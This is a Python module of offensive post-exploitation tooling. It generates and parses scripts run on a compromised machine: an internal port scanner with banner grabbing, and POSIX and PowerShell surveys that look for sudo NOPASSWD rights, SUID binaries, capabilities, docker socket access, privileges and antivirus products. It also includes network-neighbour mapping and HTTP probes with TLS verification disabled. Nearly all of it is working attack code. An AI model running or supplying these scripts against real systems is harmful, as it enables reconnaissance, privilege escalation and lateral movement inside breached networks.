"""Post-exploitation survey, network mapping and target-side probing scripts."""

from __future__ import annotations

import contextlib
import ipaddress
import json
import re
from urllib.parse import urlsplit

MAX_SCAN_TARGETS = 256
MAX_SCAN_PORTS = 2048
MAX_SCAN_PROBES = 131072
MAX_SURVEY_SECTION_CHARS = 8000
MAX_PROBE_URLS = 32
MAX_DNS_NAMES = 64

MAX_PROBE_TARGETS = 256
_SECTION_LINE = re.compile(r"^===PGX_SECTION ([a-z0-9_]+)===$")
_NETWORK_SECTION_LINE = re.compile(r"^===PGXNET ([a-z0-9_]+)===$")
_HOSTNAME = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9.\-]{0,251}[A-Za-z0-9])?$")
_OPEN_LINE_PREFIX = "PGXOPEN "
_DONE_LINE_PREFIX = "PGXDONE "
_ERROR_LINE_PREFIX = "PGXERR "
_DNS_LINE_PREFIX = "PGXDNS "
_HTTP_LINE_PREFIX = "PGXHTTP "

SERVICE_BY_PORT: dict[int, str] = {
    20: "ftp-data",
    21: "ftp",
    22: "ssh",
    23: "telnet",
    25: "smtp",
    53: "dns",
    67: "dhcp",
    69: "tftp",
    80: "http",
    88: "kerberos",
    110: "pop3",
    111: "rpcbind",
    123: "ntp",
    135: "msrpc",
    137: "netbios-ns",
    139: "netbios-ssn",
    143: "imap",
    161: "snmp",
    389: "ldap",
    443: "https",
    445: "microsoft-ds",
    465: "smtps",
    514: "syslog",
    587: "submission",
    636: "ldaps",
    873: "rsync",
    993: "imaps",
    995: "pop3s",
    1080: "socks",
    1433: "mssql",
    1521: "oracle",
    2049: "nfs",
    2181: "zookeeper",
    2375: "docker",
    2376: "docker-tls",
    3000: "http-alt",
    3306: "mysql",
    3389: "rdp",
    5000: "http-alt",
    5432: "postgresql",
    5672: "amqp",
    5900: "vnc",
    5985: "winrm",
    5986: "winrm-tls",
    6379: "redis",
    6443: "kubernetes-api",
    8000: "http-alt",
    8008: "http-alt",
    8080: "http-proxy",
    8081: "http-alt",
    8443: "https-alt",
    8888: "http-alt",
    9000: "http-alt",
    9092: "kafka",
    9200: "elasticsearch",
    11211: "memcached",
    27017: "mongodb",
}


def guess_service(port: int) -> str:
    return SERVICE_BY_PORT.get(port, "unknown")


# --------------------------------------------------------------------------
# Target expansion and port parsing
# --------------------------------------------------------------------------
def parse_ports(spec: str) -> list[int]:
    """Parse '22,80,443,8000-8010' into a sorted unique port list."""
    if not spec or not spec.strip():
        raise ValueError("ports must not be empty")
    ports: set[int] = set()
    for token in re.split(r"[,\s]+", spec.strip()):
        if not token:
            continue
        if "-" in token:
            bounds = token.split("-", 1)
            if not bounds[0].isdigit() or not bounds[1].isdigit():
                raise ValueError(f"invalid port range: {token!r}")
            low, high = int(bounds[0]), int(bounds[1])
            if low < 1 or high > 65535 or low > high:
                raise ValueError(f"port range out of bounds: {token!r}")
            if len(ports) + (high - low + 1) > MAX_SCAN_PORTS:
                raise ValueError(f"too many ports requested; limit is {MAX_SCAN_PORTS}")
            ports.update(range(low, high + 1))
        else:
            if not token.isdigit():
                raise ValueError(f"invalid port: {token!r}")
            port = int(token)
            if not 1 <= port <= 65535:
                raise ValueError(f"port out of bounds: {token!r}")
            ports.add(port)
        if len(ports) > MAX_SCAN_PORTS:
            raise ValueError(f"too many ports requested; limit is {MAX_SCAN_PORTS}")
    if not ports:
        raise ValueError("ports must not be empty")
    return sorted(ports)


def expand_targets(targets: list[str]) -> list[str]:
    """Expand hostnames, IPs and CIDRs into a bounded, deduplicated host list."""
    if not targets:
        raise ValueError("targets must not be empty")
    resolved: list[str] = []
    seen: set[str] = set()
    for raw in targets:
        token = str(raw).strip()
        if not token:
            continue
        if "/" in token:
            try:
                network = ipaddress.ip_network(token, strict=False)
            except ValueError as exc:
                raise ValueError(f"invalid CIDR target: {token!r}") from exc
            if network.num_addresses > MAX_SCAN_TARGETS:
                raise ValueError(
                    f"CIDR {token} has {network.num_addresses} addresses; limit is {MAX_SCAN_TARGETS}"
                )
            hosts = (
                [str(address) for address in network.hosts()]
                if network.num_addresses > 1
                else [str(network.network_address)]
            )
            for host in hosts:
                if host not in seen:
                    seen.add(host)
                    resolved.append(host)
        else:
            try:
                host = str(ipaddress.ip_address(token))
            except ValueError:
                if not _HOSTNAME.match(token):
                    raise ValueError(f"invalid target host: {token!r}") from None
                host = token
            if host not in seen:
                seen.add(host)
                resolved.append(host)
        if len(resolved) > MAX_SCAN_TARGETS:
            raise ValueError(f"too many targets; limit is {MAX_SCAN_TARGETS}")
    if not resolved:
        raise ValueError("targets must not be empty")
    return resolved


def validate_hostnames(names: list[str]) -> list[str]:
    if not names:
        raise ValueError("names must not be empty")
    if len(names) > MAX_DNS_NAMES:
        raise ValueError(f"too many names; limit is {MAX_DNS_NAMES}")
    cleaned: list[str] = []
    seen: set[str] = set()
    for raw in names:
        token = str(raw).strip().rstrip(".")
        if not token:
            raise ValueError("name must not be empty")
        try:
            host = str(ipaddress.ip_address(token))
        except ValueError:
            if not _HOSTNAME.match(token):
                raise ValueError(f"invalid hostname: {token!r}") from None
            host = token
        if host not in seen:
            seen.add(host)
            cleaned.append(host)
    return cleaned


def validate_urls(urls: list[str]) -> list[str]:
    if not urls:
        raise ValueError("urls must not be empty")
    if len(urls) > MAX_PROBE_URLS:
        raise ValueError(f"too many urls; limit is {MAX_PROBE_URLS}")
    cleaned: list[str] = []
    for raw in urls:
        token = str(raw).strip()
        if len(token) > 2048 or any(ord(char) < 33 or char.isspace() for char in token):
            raise ValueError(f"invalid url: {raw!r}")
        parsed = urlsplit(token)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            raise ValueError(f"url must be http:// or https:// with a host: {raw!r}")
        cleaned.append(token)
    return cleaned


# --------------------------------------------------------------------------
# Internal port scan (with optional banners and HTTP HEAD elicitation)
# --------------------------------------------------------------------------
def build_port_scan_script(
    hosts: list[str],
    ports: list[int],
    *,
    connect_timeout: float = 0.8,
    workers: int = 64,
    deadline_seconds: float = 120.0,
    grab_banners: bool = True,
    banner_timeout: float = 0.6,
) -> str:
    probe_total = len(hosts) * len(ports)
    if probe_total > MAX_SCAN_PROBES:
        raise ValueError(
            f"scan would run {probe_total} probes (limit {MAX_SCAN_PROBES}); split targets or ports"
        )
    payload = {
        "hosts": hosts,
        "ports": ports,
        "timeout": max(0.05, min(connect_timeout, 5.0)),
        "workers": max(1, min(workers, 256)),
        "deadline": max(1.0, deadline_seconds),
        "banners": bool(grab_banners),
        "banner_timeout": max(0.05, min(banner_timeout, 3.0)),
    }
    python_body = (
        "import concurrent.futures, json, socket, time\n"
        f"CFG = json.loads({json.dumps(json.dumps(payload))})\n"
        "HOSTS = CFG['hosts']\n"
        "PORTS = CFG['ports']\n"
        "TIMEOUT = CFG['timeout']\n"
        "WORKERS = CFG['workers']\n"
        "GRAB_BANNERS = CFG['banners']\n"
        "BANNER_TIMEOUT = CFG['banner_timeout']\n"
        "HTTP_PORTS = (80, 8000, 8008, 8080, 8081, 8888, 3000, 5000, 5001, 9000)\n"
        "STARTED = time.time()\n"
        "DEADLINE = STARTED + CFG['deadline']\n"
        "def clean_banner(data):\n"
        "    if not data:\n"
        "        return ''\n"
        "    text = data.decode('utf-8', 'replace')\n"
        "    text = ''.join(ch if (ch.isprintable() or ch == ' ') else '.' for ch in text)\n"
        "    return ' '.join(text.split())[:200]\n"
        "def probe(job):\n"
        "    if time.time() >= DEADLINE:\n"
        "        return None\n"
        "    host, port = job\n"
        "    try:\n"
        "        conn = socket.create_connection((host, port), timeout=TIMEOUT)\n"
        "    except OSError:\n"
        "        return None\n"
        "    banner = ''\n"
        "    if GRAB_BANNERS:\n"
        "        try:\n"
        "            conn.settimeout(BANNER_TIMEOUT)\n"
        "            try:\n"
        "                data = conn.recv(256)\n"
        "            except OSError:\n"
        "                data = b''\n"
        "            if not data and port in HTTP_PORTS:\n"
        "                try:\n"
        "                    conn.sendall(b'HEAD / HTTP/1.0\\r\\nHost: probe\\r\\n\\r\\n')\n"
        "                    data = conn.recv(256)\n"
        "                except OSError:\n"
        "                    data = b''\n"
        "            banner = clean_banner(data)\n"
        "        except OSError:\n"
        "            banner = ''\n"
        "    try:\n"
        "        conn.close()\n"
        "    except OSError:\n"
        "        pass\n"
        "    return [host, port, banner]\n"
        "jobs = [(h, p) for h in HOSTS for p in PORTS]\n"
        "pool_size = max(1, min(WORKERS, len(jobs)))\n"
        "with concurrent.futures.ThreadPoolExecutor(max_workers=pool_size) as pool:\n"
        "    for result in pool.map(probe, jobs):\n"
        "        if result is not None:\n"
        "            print('PGXOPEN ' + json.dumps(result), flush=True)\n"
        "exhausted = '1' if time.time() >= DEADLINE else '0'\n"
        "print('PGXDONE %d %d %.2f %s' % (len(jobs), len(HOSTS), time.time() - STARTED, exhausted), flush=True)\n"
    )
    return (
        "if command -v python3 >/dev/null 2>&1; then PY=python3; "
        "elif command -v python >/dev/null 2>&1; then PY=python; "
        'else echo "PGXERR python3 not found"; exit 127; fi\n'
        "\"$PY\" - <<'PGXSCAN_PY'\n"
        f"{python_body}"
        "PGXSCAN_PY\n"
    )


def parse_port_scan_output(text: str) -> dict[str, object]:
    open_ports: list[dict[str, object]] = []
    done: dict[str, object] | None = None
    errors: list[str] = []
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if line.startswith(_OPEN_LINE_PREFIX):
            try:
                item = json.loads(line[len(_OPEN_LINE_PREFIX) :])
            except (ValueError, TypeError):
                continue
            if not isinstance(item, list) or len(item) < 2:
                continue
            banner = str(item[2])[:300] if len(item) > 2 and item[2] is not None else ""
            open_ports.append({"host": str(item[0]), "port": int(item[1]), "banner": banner})
        elif line.startswith(_DONE_LINE_PREFIX):
            parts = line[len(_DONE_LINE_PREFIX) :].split()
            if len(parts) >= 4:
                try:
                    done = {
                        "probes": int(parts[0]),
                        "hosts": int(parts[1]),
                        "elapsed_seconds": float(parts[2]),
                        "deadline_reached": parts[3] == "1",
                    }
                except ValueError:
                    done = None
        elif line.startswith(_ERROR_LINE_PREFIX):
            errors.append(line[len(_ERROR_LINE_PREFIX) :].strip())
    return {"open_ports": open_ports, "summary": done, "errors": errors}


# --------------------------------------------------------------------------
# Network topology / DNS / HTTP probing from the target
# --------------------------------------------------------------------------
_SURVEY_POSIX = """\
section() { printf '\\n===PGX_SECTION %s===\\n' "$1"; }
section identity
id 2>&1; echo "user=$(whoami 2>/dev/null)"
section os
uname -a 2>&1; (cat /etc/os-release 2>/dev/null || true) | head -8
section host
hostname 2>&1; uptime 2>&1
section network
(ip addr 2>/dev/null || ifconfig -a 2>/dev/null || true) | head -80
echo "--- routes ---"
(ip route 2>/dev/null || route -n 2>/dev/null || true) | head -20
echo "--- resolv ---"
(cat /etc/resolv.conf 2>/dev/null || true) | head -10
section listeners
(ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null || true) | head -50
section processes
ps auxww 2>/dev/null | head -25
section sudo
(sudo -n -l 2>&1 || true) | head -20
section suid
(timeout 8 find / -xdev -perm -4000 -type f 2>/dev/null || find /usr /bin /sbin -perm -4000 -type f 2>/dev/null || true) | head -40
section capabilities
(getcap -r / 2>/dev/null || true) | head -30
section cron
(ls -la /etc/cron.d /etc/cron.daily /var/spool/cron 2>/dev/null || true) | head -30
section docker
(ls -l /var/run/docker.sock 2>/dev/null || true)
(command -v docker >/dev/null 2>&1 && echo "docker-cli=yes" || echo "docker-cli=no")
section env_keys
env 2>/dev/null | cut -d= -f1 | sort | head -50
section end
"""

_SURVEY_POWERSHELL = """\
function Section($name) { Write-Output ""; Write-Output "===PGX_SECTION $name===" }
Section identity
whoami
Write-Output ("user=" + $env:USERNAME)
Section os
Write-Output ([Environment]::OSVersion.VersionString)
(Get-CimInstance Win32_OperatingSystem -ErrorAction SilentlyContinue | Select-Object Caption,Version,BuildNumber | Out-String)
Section host
Write-Output $env:COMPUTERNAME
Write-Output $env:USERDOMAIN
Section network
(ipconfig /all | Out-String)
Section listeners
(Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue | Select-Object LocalAddress,LocalPort,OwningProcess | Sort-Object LocalPort | Format-Table -AutoSize | Out-String -Width 200)
Section processes
(Get-Process -ErrorAction SilentlyContinue | Sort-Object CPU -Descending | Select-Object -First 20 Name,Id,Path | Format-Table -AutoSize | Out-String -Width 200)
Section privileges
(whoami /priv | Out-String)
(whoami /groups | Out-String)
Section av
(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct -ErrorAction SilentlyContinue | Select-Object displayName,productState | Format-Table -AutoSize | Out-String)
Section env_keys
(Get-ChildItem Env: | Select-Object -ExpandProperty Name | Sort-Object)
Section end
"""

_SURVEY_NETWORK_POSIX = """\
net_section() { printf '\\n===PGXNET %s===\\n' "$1"; }
net_section interfaces
(ip -o addr show 2>/dev/null || ifconfig -a 2>/dev/null || true) | head -80
net_section routes
(ip route 2>/dev/null || route -n 2>/dev/null || true) | head -40
net_section dns
(grep -v '^#' /etc/resolv.conf 2>/dev/null || true) | head -20
net_section hosts
(grep -v '^#' /etc/hosts 2>/dev/null || true) | head -60
net_section neighbors
(ip neigh 2>/dev/null || arp -an 2>/dev/null || true) | head -60
net_section listeners
(ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null || true) | head -80
net_section end
"""


def build_survey_script(shell: str = "posix") -> str:
    if shell == "posix":
        return _SURVEY_POSIX
    if shell in ("powershell", "cmd"):
        return _SURVEY_POWERSHELL
    raise ValueError("shell must be posix, powershell or cmd")


def parse_survey_output(text: str) -> dict[str, str]:
    sections: dict[str, list[str]] = {}
    current: str | None = None
    for raw_line in text.splitlines():
        match = _SECTION_LINE.match(raw_line.strip())
        if match:
            current = match.group(1)
            sections.setdefault(current, [])
            continue
        if current is not None:
            sections[current].append(raw_line)
    cleaned = {name: "\n".join(lines).strip() for name, lines in sections.items()}
    cleaned.pop("end", None)
    return cleaned


def summarize_survey(sections: dict[str, str]) -> dict[str, object]:
    identity = sections.get("identity", "")
    sudo_text = sections.get("sudo", "")
    docker_text = sections.get("docker", "")
    suid_lines = [line for line in sections.get("suid", "").splitlines() if line.strip()]
    listeners = sections.get("listeners", "")
    return {
        "current_user_root": bool(re.search(r"uid=0\b", identity)),
        "sudo_nopasswd": "NOPASSWD" in sudo_text,
        "docker": "docker.sock" in docker_text or "docker-cli=yes" in docker_text,
        "suid_binaries": len(suid_lines),
        "listening_services": len([line for line in listeners.splitlines() if line.strip()]),
    }


def clip_sections(sections: dict[str, str]) -> dict[str, str]:
    clipped: dict[str, str] = {}
    for name, content in sections.items():
        if len(content) > MAX_SURVEY_SECTION_CHARS:
            omitted = len(content) - MAX_SURVEY_SECTION_CHARS
            clipped[name] = content[:MAX_SURVEY_SECTION_CHARS] + f"\n... [{omitted} chars omitted]"
        else:
            clipped[name] = content
    return clipped


def build_network_info_script() -> str:
    return _SURVEY_NETWORK_POSIX


def parse_network_info(text: str) -> dict[str, object]:
    sections: dict[str, list[str]] = {}
    current: str | None = None
    for raw_line in text.splitlines():
        match = _NETWORK_SECTION_LINE.match(raw_line.strip())
        if match:
            current = match.group(1)
            sections.setdefault(current, [])
            continue
        if current is not None:
            sections[current].append(raw_line)
    parsed_sections: dict[str, str] = {
        name: "\n".join(lines).strip() for name, lines in sections.items()
    }
    parsed_sections.pop("end", None)

    interfaces: list[dict[str, str]] = []
    current_iface: str | None = None
    for line in parsed_sections.get("interfaces", "").splitlines():
        ip_match = re.match(r"^\d+:\s+([^:\s]+)\s+inet6?\s+(\S+)", line.strip())
        if ip_match:
            name, cidr = ip_match.groups()
            interfaces.append({"name": name, "cidr": cidr})
            continue
        ifconfig_head = re.match(r"^([A-Za-z0-9_.:\-]+):?\s", line)
        if ifconfig_head and not line.startswith((" ", "\t")):
            current_iface = ifconfig_head.group(1).rstrip(":")
        if current_iface:
            addr = re.search(r"inet (?:addr:)?(\d+\.\d+\.\d+\.\d+)", line)
            if addr and not any(item["name"] == current_iface for item in interfaces):
                mask = re.search(r"(?:netmask|Mask:)\s*(\d+\.\d+\.\d+\.\d+)", line)
                prefix = ""
                if mask:
                    try:
                        prefix = "/" + str(
                            ipaddress.IPv4Network(f"0.0.0.0/{mask.group(1)}").prefixlen
                        )
                    except ValueError:
                        prefix = ""
                interfaces.append({"name": current_iface, "cidr": addr.group(1) + prefix})

    routes = [
        line.strip() for line in parsed_sections.get("routes", "").splitlines() if line.strip()
    ]
    default_gateways = []
    route_networks: list[str] = []
    for line in routes:
        if line.startswith("default"):
            via = re.search(r"via\s+(\S+)", line)
            if via:
                default_gateways.append(via.group(1))
        token = line.split()[0] if line.split() else ""
        if token and token != "default":
            with contextlib.suppress(ValueError):
                route_networks.append(str(ipaddress.ip_network(token, strict=False)))

    dns_servers: list[str] = []
    for line in parsed_sections.get("dns", "").splitlines():
        match = re.match(r"\s*nameserver\s+(\S+)", line)
        if match:
            dns_servers.append(match.group(1))

    hosts: list[dict[str, object]] = []
    for line in parsed_sections.get("hosts", "").splitlines():
        parts = line.split()
        if len(parts) >= 2:
            try:
                ipaddress.ip_address(parts[0])
            except ValueError:
                continue
            hosts.append({"ip": parts[0], "names": parts[1:]})

    neighbors: list[dict[str, str]] = []
    for line in parsed_sections.get("neighbors", "").splitlines():
        ip_neigh = re.match(r"^(\S+)\s+dev\s+(\S+)\s+lladdr\s+(\S+)\s+(\S+)", line.strip())
        if ip_neigh:
            neighbors.append(
                {
                    "ip": ip_neigh.group(1),
                    "interface": ip_neigh.group(2),
                    "mac": ip_neigh.group(3),
                    "state": ip_neigh.group(4),
                }
            )
            continue
        arp_match = re.match(r".*\((\S+)\)\s+at\s+(\S+).*on\s+(\S+)", line.strip())
        if arp_match:
            neighbors.append(
                {
                    "ip": arp_match.group(1),
                    "interface": arp_match.group(3),
                    "mac": arp_match.group(2),
                    "state": "arp",
                }
            )

    listen_sockets: list[str] = []
    for line in parsed_sections.get("listeners", "").splitlines():
        if not re.search(r"\b(LISTEN|UNCONN)\b", line):
            continue
        for match in re.finditer(r"(?:^|\s)(\S+):(\d+)\s", line + " "):
            address, port = match.groups()
            candidate = f"{address}:{port}"
            if candidate not in listen_sockets:
                listen_sockets.append(candidate)

    suggested: list[str] = []
    for item in interfaces:
        try:
            network = ipaddress.ip_interface(item["cidr"]).network
        except ValueError:
            continue
        if network.is_loopback or network.is_link_local:
            continue
        if network.num_addresses > MAX_SCAN_TARGETS:
            continue
        if str(network) not in suggested:
            suggested.append(str(network))
    for network_text in route_networks:
        try:
            network = ipaddress.ip_network(network_text, strict=False)
        except ValueError:
            continue
        if network.is_loopback or network.is_link_local or network.prefixlen == 0:
            continue
        if network.num_addresses > MAX_SCAN_TARGETS:
            continue
        if str(network) not in suggested:
            suggested.append(str(network))

    return {
        "sections_found": sorted(parsed_sections.keys()),
        "interfaces": interfaces,
        "routes": routes,
        "default_gateways": default_gateways,
        "dns_servers": dns_servers,
        "hosts": hosts,
        "neighbors": neighbors,
        "listen_sockets": listen_sockets[:100],
        "suggested_scan_targets": suggested[:32],
    }


def build_dns_resolve_script(names: list[str]) -> str:
    payload = json.dumps(names)
    python_body = (
        "import json, socket\n"
        f"NAMES = json.loads({json.dumps(payload)})\n"
        "for name in NAMES:\n"
        "    try:\n"
        "        infos = socket.getaddrinfo(name, None)\n"
        "    except OSError as exc:\n"
        "        print('PGXDNS ' + json.dumps({'name': name, 'error': str(exc)}), flush=True)\n"
        "        continue\n"
        "    mapped = {}\n"
        "    for family, _type, _proto, _canon, sockaddr in infos:\n"
        "        kind = 'ipv4' if family == socket.AF_INET else 'ipv6' if family == socket.AF_INET6 else None\n"
        "        if kind is None:\n"
        "            continue\n"
        "        values = mapped.setdefault(kind, [])\n"
        "        if sockaddr[0] not in values:\n"
        "            values.append(sockaddr[0])\n"
        "    print('PGXDNS ' + json.dumps({'name': name, 'ipv4': mapped.get('ipv4', []), 'ipv6': mapped.get('ipv6', [])}), flush=True)\n"
    )
    return (
        "if command -v python3 >/dev/null 2>&1; then PY=python3; "
        "elif command -v python >/dev/null 2>&1; then PY=python; "
        'else echo "PGXERR python3 not found"; exit 127; fi\n'
        "\"$PY\" - <<'PGXDNS_PY'\n"
        f"{python_body}"
        "PGXDNS_PY\n"
    )


def parse_dns_resolve_output(text: str) -> dict[str, object]:
    results: list[dict[str, object]] = []
    errors: list[str] = []
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if line.startswith(_DNS_LINE_PREFIX):
            try:
                item = json.loads(line[len(_DNS_LINE_PREFIX) :])
            except ValueError:
                continue
            if isinstance(item, dict):
                results.append(item)
        elif line.startswith(_ERROR_LINE_PREFIX):
            errors.append(line[len(_ERROR_LINE_PREFIX) :].strip())
    return {"results": results, "errors": errors}


def build_http_probe_script(
    urls: list[str],
    *,
    per_request_timeout: float = 4.0,
    max_body_chars: int = 1200,
) -> str:
    payload = {
        "urls": urls,
        "timeout": max(0.5, min(per_request_timeout, 30.0)),
        "max_body": max(100, min(max_body_chars, 4000)),
    }
    python_body = (
        "import json, re, ssl, urllib.error, urllib.request\n"
        f"CFG = json.loads({json.dumps(json.dumps(payload))})\n"
        "URLS = CFG['urls']\n"
        "TIMEOUT = CFG['timeout']\n"
        "MAX_BODY = CFG['max_body']\n"
        "CTX = ssl._create_unverified_context()\n"
        "KEEP_HEADERS = ('server', 'location', 'x-powered-by', 'content-type', 'x-frame-options')\n"
        "def emit(payload):\n"
        "    print('PGXHTTP ' + json.dumps(payload), flush=True)\n"
        "for url in URLS:\n"
        "    request = urllib.request.Request(url, headers={'User-Agent': 'evil-pinggy-probe/2.0'})\n"
        "    try:\n"
        "        response = urllib.request.urlopen(request, timeout=TIMEOUT, context=CTX)\n"
        "        status = getattr(response, 'status', response.getcode())\n"
        "        headers = {k.lower(): v for k, v in response.headers.items()}\n"
        "        body = response.read(MAX_BODY + 1)\n"
        "        final_url = response.geturl()\n"
        "    except urllib.error.HTTPError as exc:\n"
        "        status = exc.code\n"
        "        headers = {k.lower(): v for k, v in exc.headers.items()}\n"
        "        body = exc.read(MAX_BODY + 1)\n"
        "        final_url = url\n"
        "    except Exception as exc:\n"
        "        emit({'url': url, 'error': str(exc)[:200]})\n"
        "        continue\n"
        "    text = body[:MAX_BODY].decode('utf-8', 'replace')\n"
        "    title_match = re.search(r'<title[^>]*>(.*?)</title>', text, re.I | re.S)\n"
        "    title = re.sub(r'\\s+', ' ', title_match.group(1)).strip()[:200] if title_match else ''\n"
        "    emit({\n"
        "        'url': url,\n"
        "        'final_url': final_url,\n"
        "        'status': status,\n"
        "        'title': title,\n"
        "        'headers': {k: headers[k] for k in KEEP_HEADERS if k in headers},\n"
        "        'content_length': headers.get('content-length'),\n"
        "        'redirected': final_url != url,\n"
        "        'body_preview': ' '.join(text.split())[:MAX_BODY],\n"
        "    })\n"
    )
    return (
        "if command -v python3 >/dev/null 2>&1; then PY=python3; "
        "elif command -v python >/dev/null 2>&1; then PY=python; "
        'else echo "PGXERR python3 not found"; exit 127; fi\n'
        "\"$PY\" - <<'PGXHTTP_PY'\n"
        f"{python_body}"
        "PGXHTTP_PY\n"
    )


def parse_http_probe_output(text: str) -> dict[str, object]:
    results: list[dict[str, object]] = []
    errors: list[str] = []
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if line.startswith(_HTTP_LINE_PREFIX):
            try:
                item = json.loads(line[len(_HTTP_LINE_PREFIX) :])
            except ValueError:
                continue
            if isinstance(item, dict):
                results.append(item)
        elif line.startswith(_ERROR_LINE_PREFIX):
            errors.append(line[len(_ERROR_LINE_PREFIX) :].strip())
    return {"results": results, "errors": errors}
